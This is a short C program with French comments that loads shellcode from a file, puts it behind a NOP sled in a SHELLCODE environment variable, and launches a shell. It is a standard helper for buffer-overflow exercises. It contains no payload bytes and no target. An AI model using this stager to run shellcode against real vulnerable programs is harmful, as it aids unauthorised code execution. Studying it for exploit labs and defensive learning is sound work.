#include <unistd.h>
#include <string.h>
#include <stdio.h>
#define NOP 0x90

int main() {
    FILE *file_shellcode;
    file_shellcode = fopen("shellcode", "r");
    char shellcode[67];
    size_t octets_lus;

    // Lecture par blocs
    while ((octets_lus = fread(shellcode, 1, 66, file_shellcode)) > 0) {
        // Traitement des données lues (qui peuvent contenir \n ou \0)
        fwrite(shellcode, 1, octets_lus, stdout); 
    }
    fclose(file_shellcode);
    char shell[200];
    memset(shell, NOP, 200);
    memcpy(&shell[200-66], shellcode,66);
    setenv("SHELLCODE", shell, 1);
    system("bash");
    return (0);
}